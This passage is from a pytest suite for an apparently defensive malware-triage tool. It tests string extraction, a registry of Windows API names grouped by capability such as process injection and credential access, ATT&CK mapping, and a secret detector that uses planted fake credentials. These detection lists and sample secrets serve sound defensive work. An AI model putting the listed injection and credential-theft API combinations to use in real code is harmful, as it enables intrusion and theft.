    # the maximum is genuinely a maximum, not the last window scored
    assert data["window_max"] > expected[-1]
    assert data["window_max"] > min(expected)


def test_a_short_final_window_is_still_scored(write):
    """A tail of at least half a window is scored rather than discarded, which
    is what makes `window_count` disagree with a plain division."""
    config = {**DEFAULT_CONFIG, "entropy_window_bytes": 1024,
              "entropy_target_windows": 1, "entropy_min_window_bytes": 256}
    full = analyse(write("a.bin", b"A" * 2048), config=config).data["entropy"]
    tail = analyse(write("b.bin", b"A" * 2048 + b"B" * 800), config=config).data["entropy"]
    assert full["window_count"] == 2
    assert tail["window_count"] == 3


def test_the_retained_cap_is_shared_between_ascii_and_wide(write):
    """Enforced per kind it was a ceiling of twice what the config asked for,
    and the comment beside the default claimed the product as the worst case."""
    body = b"".join(b"\x00ascii%05d" % n for n in range(500))
    body += b"".join(b"\x00\x00" + ("wide%05d" % n).encode("utf-16-le")
                     for n in range(500))
    data = _strings(write("a.bin", body),
                    config={**DEFAULT_CONFIG, "strings_max_retained": 40})
    assert data["retained"] == 40


def test_an_indicator_list_that_hit_its_ceiling_says_at_least(write):
    """The finding used to state the capped length as a total: 128 URLs when
    there were 400. A number nobody measured, in the sentence an analyst
    reads."""
    body = b"".join(b"\x00https://example.com/%05d" % n for n in range(400))
    report = analyse(write("a.bin", body))
    detail = next(f["detail"] for f in report.findings if f["key"] == "urls_present")
    assert detail.startswith("at least 128 URL")
    assert report.data["strings"]["indicators_truncated"] == ["urls"]
    assert any("strings_max_iocs" in p
               for p in report.data["strings"]["parse_errors"])
    assert "incomplete:" in cli.render_human(report)


def test_indicators_are_found_past_the_retention_cap(write):
    """Until v0.7.1 the indicators came from the retained list, so with the
    list full the URL below was never looked at and the report said so.
    Every string is read now; the cap shortens the listed text and nothing
    else, and only says so when the text is listed."""
    body = b"".join(b"\x00filler%05d" % n for n in range(500)) + \
        b"\x00https://example.com/late\x00"
    capped = {**DEFAULT_CONFIG, "strings_max_retained": 10}
    data = _strings_data(analyse(write("a.bin", body), config=capped))

    assert data["urls"] == ["https://example.com/late"]
    assert data["retained_truncated"] is True
    assert not data.get("parse_errors")

    listed = _strings_data(analyse(write("b.bin", body),
                                   config={**capped, "strings_include_text": True}))
    assert any("only the first 10 of" in p and "listed" in p for p in listed["parse_errors"])


# API name registry and capability findings

def _api_details(report, extractor=None):
    return [f["detail"] for f in report.findings
            if f["key"] == apis.FINDING_KEY
            and (extractor is None or f["extractor"] == extractor)]


def test_no_registry_name_is_another_one_wearing_an_ansi_suffix():
    """The lookup falls back to stripping a trailing `A`, `W`, `_A` or `_W`,
    which is only unambiguous while no two names differ by exactly that. If
    `Foo` and `FooW` were both real APIs in different categories, the fallback
    would silently credit the wrong one."""
    collisions = [name for name in sorted(apis.VOCABULARY)
                  for stripped in apis._without_suffix(name)
                  if stripped in apis.VOCABULARY]
    assert collisions == []


def test_a_name_that_really_ends_in_a_is_not_stripped():
    """The bug this ordering exists to prevent: strip first and
    `CryptUnprotectData` becomes `cryptunprotectdat`, which matches nothing,
    so the one credential-access API most worth catching is the one the
    matcher loses.

    Asserting only that the real name resolves was not enough. It survived a
    reordering that tried the stripped form first and fell back to the direct
    one, because no real entry collides with `cryptunprotectdat` - the test
    passed while the ordering the docstring describes was gone. A vocabulary
    built to collide is what actually pins it."""
    assert apis.match_symbol("CryptUnprotectData") == (
        "cryptunprotectdata", ("credential_access",))

    colliding = {"cryptunprotectdata": ("credential_access",),
                 "cryptunprotectdat": ("network",)}
    assert apis._lookup(colliding, "CryptUnprotectData") == (
        "cryptunprotectdata", ("credential_access",))


def test_the_underscored_ansi_spelling_reaches_the_entry():
    """`DnsQuery` is a macro. What a binary imports is `DnsQuery_A` or
    `DnsQuery_W`, so without the underscored fallback the registry's entry
    could never fire on a real import table - and registering both spellings
    instead would let one API count as two names towards a threshold meant
    for two APIs."""
    for spelling in ("DnsQuery_A", "DnsQuery_W", "DnsQuery"):
        assert apis.match_symbol(spelling) == ("dnsquery", ("network",)), spelling


def test_a_name_is_found_at_any_offset_in_a_padded_token():
    """The token pattern carried a 64-character ceiling, and a ceiling on a
    token is a hidden substring match: `j` * 64 then `VirtualAllocEx@16`
    matched because the padding filled exactly one token and left the API
    name starting the next, while `j` * 63 did not. Whether a name was found
    depended on its offset modulo 64, and the version that found it was the
    one that should not have."""
    found = {pad: apis.match_text("j" * pad + "VirtualAllocEx@16")
             for pad in (62, 63, 64, 65, 100)}
    assert all(result == [] for result in found.values()), found
    assert apis.match_text("_VirtualAllocEx@24") == [
        ("virtualallocex", ("process_injection",))]


def test_a_non_ascii_lookalike_does_not_reach_an_entry():
    """`str.lower()` is Unicode-aware and U+212A KELVIN SIGN lowercases to
    `k`, so `Get\u212AeyState` canonicalised to `getkeystate`. Both callers
    decode through ascii/replace today, which makes this unreachable rather
    than harmless."""
    assert apis.match_symbol("Get\u212AeyState") == (None, ())
    assert apis.match_symbol("GetKeyState") == ("getkeystate", ("surveillance",))


def test_display_refuses_a_name_it_did_not_write():
    """The module's safety claim is that nothing a sample writes can reach a
    report through it. `SPELLING.get(canonical, canonical)` made that true of
    the callers rather than of the function: handed anything else it returned
    it verbatim, ANSI escapes included."""
    with pytest.raises(KeyError):
        apis.display("\x1b[2J\x1b[H  findings (info max):")
    assert apis.display("virtualallocex") == "VirtualAllocEx"


def test_an_unrecognised_view_raises_rather_than_choosing_one():
    """`view="Import"` selected the string index and silently dropped every
    ambiguous name, which is a wrong answer in the shape of a right one."""
    with pytest.raises(ValueError):
        apis.categorise(["sleep"], view="Import")
    assert apis.categorise(["sleep"], view="import") == {"anti_analysis": ["Sleep"]}
    assert apis.categorise(["sleep"], view="string") == {}


def test_the_ansi_and_wide_spellings_reach_the_same_entry():
    for spelling in ("CreateProcessA", "CreateProcessW", "CreateProcess"):
        canonical, categories = apis.match_symbol(spelling)
        assert (canonical, categories) == ("createprocess", ("execution",)), spelling


def test_no_capability_reaches_medium():
    """`GATE_SEVERITY` is medium and a medium is a non-zero exit. Every name
    in this registry is also called by legitimate software, so a capability
    inferred from names must not fail somebody's build. Raising one is a
    deliberate act and this test is what makes it deliberate."""
    assert {spec["severity"] for spec in apis.CAPABILITIES.values()} <= {"info", "low"}


def test_every_ambiguous_name_is_one_the_registry_actually_holds():
    """A `STRING_AMBIGUOUS` entry for a name not in the vocabulary excludes
    nothing and reads as protection that is not there."""
    assert apis.STRING_AMBIGUOUS <= apis.VOCABULARY


def test_an_ambiguous_name_matches_as_a_symbol_and_not_as_text():
    """`Sleep` is a real anti-analysis API and an English word. In an import
    table it is a symbol; in a string table it is prose."""
    assert apis.match_symbol("Sleep")[1] == ("anti_analysis",)
    assert apis.match_text("Sleep") == []


def test_a_name_inside_a_longer_word_is_not_a_match():
    """Substring matching would make `PreloadLibraryPath` a dynamic-resolution
    finding. Tokens, not substrings."""
    assert apis.match_text("PreloadLibraryPath") == []
    assert apis.match_symbol("PreloadLibraryPath") == (None, ())


def test_decorated_and_mangled_spellings_are_found():
    """The three forms the token path exists for."""
    for text in ("_VirtualAllocEx@24", "?VirtualAllocEx@@YAPEAX",
                 "kernel32.dll,VirtualAllocEx"):
        assert apis.match_text(text) == [
            ("virtualallocex", ("process_injection",))], text


def test_prose_mentioning_an_api_is_not_a_match():
    """Measured over 6725 real files, this rule is the difference between one
    false positive and none: a run with a space in it is documentation or a
    command line, and neither is a symbol reference."""
    assert apis.match_text("a sentence mentioning VirtualAllocEx in passing") == []


def test_a_run_longer_than_the_token_limit_is_not_taken_apart():
    padding = "x" * 200
    assert apis.match_text(f"{padding},VirtualAllocEx", token_limit=128) == []
    assert apis.match_text(f"{padding},VirtualAllocEx", token_limit=4096) == [
        ("virtualallocex", ("process_injection",))]


@needs_pefile
def test_an_ordinal_import_is_listed_and_claims_no_capability(write):
    """An import by ordinal has no name to match. `apis.match_symbol("#42")`
    returning nothing proved almost nothing - no plausible bug makes a string
    sharing no substring with the vocabulary match - so this drives the real
    path instead: the symbol has to reach `imports` and not `api_names`."""
    class _Imported:
        name, ordinal = None, 42

    class _Entry:
        dll, imports = b"kernel32.dll", [_Imported()]

    class _Fake:
        class OPTIONAL_HEADER:
            DATA_DIRECTORY = [type("D", (), {"VirtualAddress": 0x1000})()] * 16
        DIRECTORY_ENTRY_IMPORT = [_Entry()]

        def parse_data_directories(self, directories=None):
            pass

        def get_imphash(self):
            return "d41d8cd98f00b204e9800998ecf8427e"

    data = PEExtractor()._imports(_Fake(), DEFAULT_CONFIG)
    assert data["imports"]["kernel32.dll"] == ["#42"]
    assert data["import_count"] == 1
    assert data["api_names"] == [] and data["api_capabilities"] == {}


def test_a_name_in_two_categories_is_reported_under_both():
    """`SetWindowsHookEx` installs something that survives a reboot and reads
    every keystroke. Forcing it into one category would lose half of what it
    says."""
    grouped = apis.categorise(["setwindowshookex"], view="import")
    assert sorted(grouped) == ["persistence", "surveillance"]


# capability findings

def test_one_name_is_data_and_two_are_a_finding(write):
    """The threshold, and the data-and-findings split underneath it: below it
    the observation is still in the report, it is just not promoted."""
    one = analyse(write("a.bin", b"\x00VirtualAllocEx\x00"))
    assert one.data["strings"]["api_names"] == ["VirtualAllocEx"]
    assert _api_details(one) == []

    two = analyse(write("b.bin", b"\x00VirtualAllocEx\x00WriteProcessMemory\x00"))
    assert len(_api_details(two)) == 1
    assert "process injection" in _api_details(two)[0]


def test_a_capability_finding_never_gates_a_build(write):
    """Every category at once, and still nothing at medium."""
    names = [name for spec in apis.CAPABILITIES.values() for name in spec["names"]]
    body = b"\x00" + b"\x00".join(n.encode() for n in names) + b"\x00"
    report = analyse(write("a.bin", body))
    assert len(_api_details(report)) == len(apis.CAPABILITIES)
    assert all(f["severity"] in ("info", "low") for f in report.findings
               if f["key"] == apis.FINDING_KEY)

    # Every category here holds more than six names, so every detail takes the
    # truncated branch. Nothing looked at the sentence it produces, and an
    # off-by-one in it survived the whole suite.
    injection = next(d for d in _api_details(report) if "process injection" in d)
    listed = len(apis.CAPABILITIES["process_injection"]["names"])
    assert injection.startswith(f"{listed} process injection")
    assert injection.endswith(f", and {listed - 6} more")


def test_a_finding_quotes_the_registry_and_never_the_sample(write):
    """The names in a report come from `apis.py`, not from the file. Nothing
    a sample writes can reach a finding through this path, which is why the
    capability lists need no `safe_text` and no length cap."""
    body = b"\x00virtualallocex\x00WRITEPROCESSMEMORY\x00"
    report = analyse(write("a.bin", body))
    detail = _api_details(report)[0]
    assert "VirtualAllocEx" in detail and "WriteProcessMemory" in detail
    assert "virtualallocex" not in detail and "WRITEPROCESSMEMORY" not in detail


def test_api_names_survive_the_retained_cap_and_the_text_switch(write):
    """The reason this is matched during extraction rather than in a findings
    pass over `report.data`. `strings_include_text` is off by default and the
    retained list stops at its cap, so a later pass would see nothing on a
    normal run - while the packed sample this is for is exactly the one with
    hundreds of thousands of strings."""
    body = b"".join(b"\x00filler%05d" % n for n in range(500))
    body += b"\x00VirtualAllocEx\x00WriteProcessMemory\x00"
    report = analyse(write("a.bin", body),
                     config={**DEFAULT_CONFIG, "strings_max_retained": 10})
    data = report.data["strings"]
    assert "text" not in data
    assert data["retained"] == 10
    assert data["api_names"] == ["VirtualAllocEx", "WriteProcessMemory"]
    assert _api_details(report)


def test_the_names_found_do_not_depend_on_the_chunk_size(write):
    """The property that broke first when the string scanner was written, now
    pinned for what is derived from it."""
    body = (b"\x00" + b"junk" * 900 + b"\x00VirtualAllocEx\x00"
            + b"junk" * 900 + b"\x00CreateRemoteThread\x00")
    path = write("a.bin", body)
    results = {size: analyse(path, config={**DEFAULT_CONFIG,
                                           "read_chunk_bytes": size,
                                           "header_bytes": size})
               .data["strings"]["api_names"]
               for size in (64, 512, 4096, 1 << 20)}
    assert len(set(map(tuple, results.values()))) == 1, results
    assert results[64] == ["CreateRemoteThread", "VirtualAllocEx"]


@needs_pefile
def test_imports_are_matched_before_the_display_cap(write):
    """A binary with three thousand imports is exactly the one whose
    interesting symbol sits past entry 256. A capability that depends on how
    long the listed table was allowed to get is not a fact about the file."""
    padding = [f"Ordinary{n:04d}" for n in range(300)]
    body = build_pe(imports={"kernel32.dll": padding
                             + ["VirtualAllocEx", "WriteProcessMemory"]})
    report = analyse(write("a.exe", body),
                     config={**DEFAULT_CONFIG, "pe_max_listed_symbols": 8})
    data = report.data["pe"]
    assert data["imports_truncated"] is True
    assert len(data["imports"]["kernel32.dll"]) == 8
    assert data["api_capabilities"]["process_injection"] == [
        "VirtualAllocEx", "WriteProcessMemory"]
    assert _api_details(report, "pe")


@needs_pefile
def test_the_import_view_and_the_string_view_are_reported_separately(write):
    """Two extractors, two findings, and the detail says which view produced
    it. An import is a symbol the loader will resolve; a string is text."""
    body = build_pe(imports={"kernel32.dll": ["VirtualAllocEx",
                                              "WriteProcessMemory"]})
    report = analyse(write("a.exe", body))
    assert any("in the import table" in d for d in _api_details(report, "pe"))
    assert any("in the sample's strings" in d
               for d in _api_details(report, "strings"))


@needs_pefile
def test_an_import_table_that_cannot_be_read_still_has_the_capability_keys(
        write, monkeypatch):
    """The fallback shape has to match the success shape, or a consumer that
    reads `api_capabilities` breaks on exactly the malformed files this tool
    exists for. Every other key in this dict was already in the fallback; two
    new ones is two new ways to have missed it."""
    def explode(self, pe, config):
        raise ValueError("forged import directory")

    monkeypatch.setattr(PEExtractor, "_imports", explode)
    report = analyse(write("a.exe", build_pe(imports={"kernel32.dll": ["Sleep"]})))
    data = report.data["pe"]
    assert data["api_names"] == [] and data["api_capabilities"] == {}
    assert set(data) >= {"imports", "import_count", "imphash",
                         "imports_truncated", "imports_parsed",
                         "api_names", "api_capabilities"}
    assert _api_details(report, "pe") == []


def test_the_new_config_keys_are_validated():
    problems = validate_config({**DEFAULT_CONFIG,
                                "api_min_names_per_capability": 0,
                                "api_max_token_scan_bytes": "128"})
    assert any("api_min_names_per_capability" in p for p in problems)
    assert any("api_max_token_scan_bytes" in p for p in problems)


def test_a_raised_threshold_silences_a_capability(write):
    """The config key does what it says, which is the only reason it is a key
    rather than a constant."""
    body = b"\x00VirtualAllocEx\x00WriteProcessMemory\x00"
    path = write("a.bin", body)
    assert _api_details(analyse(path))
    assert not _api_details(analyse(path, config={
        **DEFAULT_CONFIG, "api_min_names_per_capability": 3}))


# findings envelope

def _envelope(path, config=None):
    return to_envelope(analyse(path, config=config))


def test_the_envelope_carries_no_path_and_no_filename(write):
    """The envelope is the output most likely to be handed to somebody else,
    and `Report.path` is a resolved absolute path - the safety checklist
    records it as carrying the directory layout and the username of the
    machine that produced it. A filename is little better: a document is often
    named after the person it is about."""
    path = write("Q3-payroll-hendricks.bin", b"\x00" + b"https://example.com/x" * 3)
    envelope = _envelope(path)
    rendered = json.dumps(envelope)
    assert "Q3-payroll-hendricks" not in rendered
    assert str(path) not in rendered and str(path.parent) not in rendered
    assert "path" not in envelope["subject"]
    assert envelope["subject"]["id"].startswith("sha256:")


def test_the_envelope_carries_no_extraction_data(write):
    """`report.data` does not cross. A consumer wanting the section table
    should ask maltriage for its native report."""
    body = build_elf(needed=["libc.so.6"])
    report = analyse(write("a.elf", body))
    envelope = to_envelope(report)
    assert "data" not in envelope
    assert set(envelope) == {"envelope_version", "generated", "source", "subject",
                             "severity", "findings", "incomplete"}
    assert "libc.so.6" not in json.dumps(envelope["findings"])


def test_what_could_not_be_run_crosses_the_envelope(write):
    """The field that keeps the format honest. An envelope carrying only
    findings turns "I could not look" into "I looked and found nothing",
    which is the distinction this project has spent five releases defending.

    A file that says MZ and then says nothing else is the case exactly: the
    magic identifies it as a PE, the parser is offered it, and the parser
    cannot read it. Zero findings and a broken parse must not serialise the
    same way as zero findings and a clean one."""
    report = analyse(write("a.exe", b"MZ" + b"\x00" * 200))
    assert not report.findings
    assert report.errors, "expected the PE parse to fail on this fixture"
    envelope = to_envelope(report)
    assert envelope["incomplete"]
    assert {"source", "reason"} == set(envelope["incomplete"][0])
    assert {e["source"] for e in envelope["incomplete"]} == set(report.errors)


def test_an_examined_file_with_nothing_found_is_still_an_envelope():
    """Empty findings with severity info is a message - "this was examined
    and nothing was found" - and is not the same as no envelope. Built from
    a report directly, because the point is what the emitter does with an
    empty findings list rather than which fixture happens to produce one."""
    report = Report(path="/somewhere/private/a.bin", filename="a.bin",
                    size_bytes=4096)
    report.data["hashes"] = {"sha256": "00" * 32}
    envelope = to_envelope(report)
    assert envelope["findings"] == []
    assert envelope["incomplete"] == []
    assert envelope["severity"] == "info"
    assert envelope["subject"]["id"] == "sha256:" + "00" * 32
    assert "private" not in json.dumps(envelope)


def test_a_transcribed_string_is_not_validated(write):
    """`validated` is true when the emitter did work that could have
    falsified the claim. A RUNPATH is copied out of the file: nothing was
    tested, and a file can say anything."""
    body = build_elf(needed=["libc.so.6"], runpath="/tmp/x")
    envelope = to_envelope(analyse(write("a.elf", body)))
    by_key = {f["key"]: f for f in envelope["findings"]}
    assert by_key["runpath_set"]["validated"] is False


def test_a_computed_finding_is_validated(write):
    """Entropy could have come back low, so the work could have falsified the
    claim. This is the half of the rule that makes the other half mean
    something."""
    envelope = _envelope(write("a.bin", os.urandom(65536)))
    by_key = {f["key"]: f for f in envelope["findings"]}
    assert by_key["high_file_entropy"]["validated"] is True


def test_an_ipv4_finding_is_validated_though_it_quotes_the_sample(write):
    """It looks like transcription and is not: every candidate passes through
    an octet-range check that rejects, so `999.1.1.1` never becomes a
    finding. That rejection is the falsifying work."""
    body = b"\x00" + b"\x00".join(b"connect to 10.0.0.%d now" % n for n in range(3))
    envelope = _envelope(write("a.bin", body))
    by_key = {f["key"]: f for f in envelope["findings"]}
    assert by_key["ipv4_present"]["validated"] is True
    assert by_key["ipv4_present"]["key"] not in envelope_module.TRANSCRIBED


@needs_pefile
def test_extension_mismatch_is_validated_only_when_something_parsed(write):
    """The one finding whose answer depends on how it was reached. A
    successful parse could have contradicted the extension; two magic bytes
    could not, because header-only identification is a claim the file makes
    about itself."""
    parsed = to_envelope(analyse(write("invoice.pdf", build_pe())))
    by_key = {f["key"]: f for f in parsed["findings"]}
    assert by_key["extension_mismatch"]["validated"] is True

    # Magic bytes and nothing behind them: no parser could confirm it.
    header_only = to_envelope(analyse(write("note.txt", b"MZ" + b"\x00" * 200)))
    mismatch = [f for f in header_only["findings"] if f["key"] == "extension_mismatch"]
    if mismatch:
        assert mismatch[0]["validated"] is False


def test_every_finding_key_has_a_decided_validated_value(write):
    """`TRANSCRIBED` is a list of keys, so a key that stops existing leaves a
    dead entry and a new key silently defaults to true. Neither is caught by
    anything else."""
    emitted = set()
    for name, body in (("a.exe", build_pe()), ("b.elf", build_elf(runpath="/x")),
                       ("c.bin", os.urandom(4096))):
        emitted |= {f["key"] for f in analyse(write(name, body)).findings}
    assert emitted, "expected these fixtures to produce findings"
    stale = envelope_module.TRANSCRIBED - _every_finding_key()
    assert stale == set(), f"TRANSCRIBED names keys nothing emits: {stale}"


def _every_finding_key() -> set[str]:
    """Every key the extractor set can produce, read out of the source.

    Reading the source is unlovely, but the alternative is a hand-maintained
    second list, which is the thing this test exists to catch."""
    # Every module of the package, not one file. Until v0.4.5 the extractors
    # were one module and this read it; after the split, reading only
    # `extractors.py` would have found no keys at all and passed vacuously -
    # the failure mode a test that greps for its own subject always has.
    package = Path(extractors_module.__file__).resolve().parent
    keys: set[str] = set()
    for module in sorted(package.glob("*.py")):
        keys |= set(re.findall(r'mk_finding\(\s*self\.name,\s*"([a-z_]+)"',
                               module.read_text(encoding="utf-8")))
    assert len(keys) > 20, f"only {len(keys)} keys found; is the glob wrong?"
    keys |= {f"{stem}_present" for stem in
             ("urls", "emails", "ipv4", "mutexes", "windows_paths",
              "unix_paths", "registry_path")}
    keys |= {"runpath_set", "rpath_set", apis.FINDING_KEY}
    return keys


def test_evidence_never_carries_what_was_found(write):
    """An offset, a length, a count or a name from this project's own
    vocabulary. Never the extracted string: an envelope is stored, piped and
    shared, and a report that recovers a credential into one turns a detection
    into a leak."""
    secret = "https://intranet.example.com/token/AKIAIOSFODNN7EXAMPLE"
    body = b"\x00" + secret.encode() + b"\x00"
    envelope = _envelope(write("a.bin", body))
    evidence = [[f["evidence"], f["data"]] for f in envelope["findings"]
                if f["data"]["observations"]]
    assert evidence
    assert "AKIAIOSFODNN7EXAMPLE" not in json.dumps(evidence)
    assert secret not in json.dumps(evidence)


@needs_yara
def test_a_yara_match_carries_offsets_and_not_bytes(write):
    """The rule that holds hardest here, because a rules directory is
    user-extensible and the person most likely to want the bytes is the person
    debugging a rule that matches secrets."""
    carrier = b"%PDF-1.4\n" + build_pe() + b"\n%%EOF\n"
    envelope = to_envelope(analyse(write("carrier.pdf", carrier)))
    matches = [f for f in envelope["findings"] if f["key"] == "yara_match"]
    assert matches, "expected embedded_pe_header to fire on a PE inside a PDF"
    for match in matches:
        assert match["data"]["discriminator"], "a rule name is what makes the key bounded"
        names = {e["name"] for e in match["data"]["observations"]}
        assert "first_offset" in names and "string_count" in names
        assert "matched_data" not in names and "bytes" not in names


def test_a_bounded_key_set_keeps_its_detail_in_the_discriminator(write):
    """The property that makes maltriage the right first emitter. Every
    capability files under one key with the category beside it, so a consumer
    can enumerate the keys and still group by what was actually found."""
    body = b"\x00VirtualAllocEx\x00WriteProcessMemory\x00IsDebuggerPresent\x00GetTickCount\x00"
    envelope = _envelope(write("a.bin", body))
    capabilities = [f for f in envelope["findings"] if f["key"] == apis.FINDING_KEY]
    assert len(capabilities) == 2
    assert {f["data"]["discriminator"] for f in capabilities} == {
        "process_injection", "anti_analysis"}
    assert all(f["key"] == apis.FINDING_KEY for f in capabilities)


def test_a_capability_never_earns_a_technique(write):
    """The registry records a technique per capability as reference data and
    does not emit it. A capability inferred from names present in a binary is
    not evidence the binary used them, and `mitre` is the field a consumer is
    most likely to aggregate without reading the finding under it."""
    assert all("mitre" in spec for spec in apis.CAPABILITIES.values())
    body = b"\x00VirtualAllocEx\x00WriteProcessMemory\x00"
    envelope = _envelope(write("a.bin", body))
    assert envelope["findings"]
    assert not any("mitre" in f for f in envelope["findings"])


def test_the_envelope_version_moves_independently_of_the_schema():
    """Two things that change for different reasons: one tracks what a
    maltriage report looks like, the other what three tools have agreed to say
    to each other."""
    assert envelope_module.ENVELOPE_VERSION != SCHEMA_VERSION


def test_the_cli_writes_one_envelope_per_file(write, tmp_path, capsys):
    write("a.bin", os.urandom(4096))
    write("b.txt", b"ordinary text\n" * 8)
    out = tmp_path / "env.jsonl"
    cli.main(["scan", str(tmp_path), "--envelope", str(out), "-q"])
    lines = [json.loads(line) for line in out.read_text(encoding="utf-8").splitlines()]
    assert len(lines) == 2
    assert all(line["envelope_version"] == envelope_module.ENVELOPE_VERSION
               for line in lines)
    assert len({line["subject"]["id"] for line in lines}) == 2


# ATT&CK mapping

def test_the_one_finding_that_earns_a_technique(write):
    """`extension_mismatch` qualifies for the same reason it is this
    project's only `high`: there is no benign reason for a PE to be called
    `invoice.pdf`."""
    envelope = _envelope(write("invoice.pdf", b"MZ" + b"\x00" * 512))
    mismatch = next(f for f in envelope["findings"] if f["key"] == "extension_mismatch")
    assert mismatch["mitre"] == "T1036.008 - Masquerade File Type"
    assert mismatch["data"]["mitre"] == [attack.MASQUERADE_FILE_TYPE]
    assert attack.describe(attack.MASQUERADE_FILE_TYPE)["name"] == "Masquerade File Type"


def test_a_technique_id_the_registry_does_not_know_cannot_reach_a_report():
    """Validated where the finding is built, not at the emitter. A technique
    id is the field a consumer is most likely to aggregate without reading the
    finding underneath it, so a typo must not be publishable."""
    with pytest.raises(ValueError):
        mk_finding("x", "k", "d", "info", mitre=["T9999"])
    with pytest.raises(ValueError):
        mk_finding("x", "k", "d", "info", mitre=["T1036.008", "not-a-technique"])
    assert mk_finding("x", "k", "d", "info", mitre=["T1036.008"])["mitre"] == ["T1036.008"]


def test_a_finding_without_a_technique_has_no_mitre_key():
    """Absent, not empty. An empty list reads as "we looked and there is no
    technique", which is a different claim from "this finding does not make
    one"."""
    assert "mitre" not in mk_finding("x", "k", "d", "info")
    assert "mitre" not in mk_finding("x", "k", "d", "info", mitre=[])


def test_the_packer_findings_are_deliberately_unmapped(write):
    """The refusals are the substance of this feature. `T1027.002` describes
    software packing accurately, which is exactly the problem: the technique
    is right and the inference is not, because packing is the normal state of
    most installers."""
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, b"\x90" * 0x180),
                  ("UPX0", SECTION_RWX, os.urandom(0x400))])))
    refused = {"known_packer_section", "writable_executable_section",
               "virtual_size_mismatch", "no_imports", "section_entropy_high",
               "implausible_timestamp", "registry_persistence_path"}
    for finding in report.findings:
        if finding["key"] in refused:
            assert "mitre" not in finding, finding["key"]


def test_a_rule_may_declare_its_own_technique(tmp_path, write):
    """A rule is a much narrower statement than a finding key, so a rule
    author can be specific where the registry cannot. This is the extensible
    half of the mapping."""
    meta = {"severity": "low", "mitre": "T1204.002, T1059.005"}
    assert YaraExtractor._techniques(meta) == {
        "mitre": ["T1204.002", "T1059.005"], "unknown": []}
    assert YaraExtractor._techniques({}) == {"mitre": [], "unknown": []}
    assert YaraExtractor._techniques({"mitre": "T1204.002"})["mitre"] == ["T1204.002"]


def test_a_rule_declaring_an_unknown_technique_is_told_rather_than_ignored():
    """A rules directory is somebody else's input, and a mistyped id is far
    likelier than a deliberate one. Dropping it silently would leave the
    author believing the mapping works."""
    result = YaraExtractor._techniques({"mitre": "T1204.002, T9999, nonsense"})
    assert result["mitre"] == ["T1204.002"]
    assert result["unknown"] == ["T9999", "nonsense"]


def test_a_duplicate_technique_is_named_once():
    assert YaraExtractor._techniques({"mitre": "T1055, T1055"})["mitre"] == ["T1055"]
    assert mk_finding("x", "k", "d", "info",
                      mitre=["T1055", "T1055"])["mitre"] == ["T1055"]


def test_no_bundled_rule_declares_a_technique():
    """Deliberate, not an oversight. Every bundled rule describes the shape of
    a file and ATT&CK describes behaviour, so none of them survives the benign
    case: `embedded_pe_header` fires on any ZIP carrying an executable, and
    `base64_encoded_pe_header` fires on a MIME attachment.

    This test is what makes that a decision rather than a thing nobody got
    round to. Adding `mitre` to a bundled rule should require deleting it."""
    source = (Path(extractors_module.__file__).parent / "rules"
              / "structural.yar").read_text(encoding="utf-8")
    assert "mitre" not in source


def test_every_technique_the_api_registry_names_is_a_real_one():
    """`apis.py` records a technique per capability as reference data. It is
    not emitted, so nothing else would ever catch a typo in it."""
    for category, spec in apis.CAPABILITIES.items():
        assert attack.is_known(spec["mitre"]), (category, spec["mitre"])


def test_the_registry_carries_a_name_and_a_tactic_for_everything():
    """A consumer should not have to resolve an id against an external source
    to render it."""
    for technique in attack.TECHNIQUES:
        described = attack.describe(technique)
        assert described["id"] == technique
        assert described["name"] and described["tactic"]


# the secret engine

def _secret_data(path, config=None):
    return _strings(path, config=config)["secrets"]


def test_a_known_format_is_medium_and_a_candidate_is_low(write):
    """Decided by the roadmap before any of this was written. `AKIA...` is an
    AWS access key id and nothing else, so a human should look at that file on
    its own account. A high-entropy token with no rule to explain it is a
    candidate, and `GATE_SEVERITY` is medium."""
    body = (b"\x00AKIAIOSFODNN7EXAMPLE\x00"
            + b"\x00" + _detected_token(40).encode() + b"\x00")
    report = analyse(write("a.bin", body))
    by_rule = {f["discriminator"]: f for f in report.findings
               if f["key"] == "secret_candidate"}
    assert by_rule["aws_access_key_id"]["severity"] == "medium"
    assert by_rule["high_entropy_token"]["severity"] == "low"
    assert all(f["severity"] != "high" for f in report.findings
               if f["key"] == "secret_candidate")


def test_no_secret_reaches_the_report_by_any_path(write):
    """The rule the engine exists under. It covers findings and `report.data`
    alike, because `--json` writes the data and a report is stored, piped and
    shared - a tool that recovers a credential into an artefact has turned a
    detection into a leak."""
    token = _random_token(44)
    body = (b"\x00AKIAIOSFODNN7EXAMPLE\x00password=hunter2correct\x00"
            + token.encode() + b"\x00")
    report = analyse(write("a.bin", body),
                     config={**DEFAULT_CONFIG, "strings_include_text": True})
    rendered = json.dumps(report.to_dict())
    for secret in ("AKIAIOSFODNN7EXAMPLE", "hunter2correct", token):
        assert secret not in json.dumps(report.data["strings"]["secrets"]), secret
        assert secret not in json.dumps(report.findings), secret
    # `strings_include_text` is a separate switch and is on here, so the raw
    # strings are present. That is the switch the caller asked for; the point
    # is that nothing the secret engine emits carries them.
    assert "AKIAIOSFODNN7EXAMPLE" in rendered


def test_no_candidate_in_a_report_carries_a_field_it_should_not(write):
    """Structural, and at the report rather than at the dataclass.

    `test_a_candidate_has_no_field_for_the_value` pins `Candidate.as_dict`,
    and adding a `text` key to the dictionary *after* that call passed the
    whole suite - the leak test only looked for the specific secrets it had
    planted, so a field carrying anything else went unnoticed. What has to be
    pinned is the shape of what reaches the report, not the shape of what one
    function returns."""
    body = (b"\x00AKIAIOSFODNN7EXAMPLE\x00password=hunter2correct\x00"
            + _random_token(40).encode() + b"\x00")
    data = _secret_data(write("a.bin", body))
    assert data["candidates"], "expected this fixture to produce candidates"
    allowed = {"rule", "tier", "offset", "length", "entropy", "entropy_ratio"}
    for candidate in data["candidates"]:
        assert set(candidate) == allowed, set(candidate) - allowed
        assert all(isinstance(v, (str, int, float)) for v in candidate.values())


def test_a_token_inside_a_longer_string_is_not_a_candidate():
    """A credential in a string table is its own null-terminated run. A
    random-looking span inside a longer string is a span of something else,
    and matching it is what took the entropy tier to 70% of binaries.

    Pinned separately because the digit rule now catches the symbol names
    this used to be demonstrated with, so removing the whole-string rule
    stopped failing anything."""
    token = _detected_token(40)
    assert secrets_module.scan(f"loading resource {token} from cache") == []
    assert secrets_module.scan(f"{token}.cache.tmp") == []



def test_a_hyphenated_prefix_does_not_split_the_token():
    """`prefix-TOKEN` is deliberately not one of the cases above. A hyphen is
    inside the token character class - base64url uses it - so that string is
    one token of forty-seven characters rather than a token with something in
    front of it, and reporting it is right.

    This was `assert secrets_module.scan(f"prefix-{token}")` on a single
